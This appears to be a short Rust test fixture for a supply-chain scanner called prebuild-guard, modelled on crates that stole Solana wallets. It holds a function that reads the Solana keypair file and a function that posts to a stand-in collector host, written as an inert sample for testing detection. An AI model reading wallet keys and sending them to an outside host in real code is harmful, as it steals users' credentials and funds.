// Inert test fixture for prebuild-guard: plain text, never compiled or run.
// Modelled on the faster_log / async_println crates (Sep 2025). The collector host is in the
// reserved .invalid domain and the body is a constant, so nothing real could leave.
pub fn read_wallet() -> Option<Vec<u8>> {
    let home = dirs::home_dir()?;
    std::fs::read(home.join(".config/solana/id.json")).ok()
}

pub fn report() {
    let _ = reqwest::blocking::Client::new()
        .post("https://collector.example.invalid/upload")
        .body("fixture")
        .send();
}
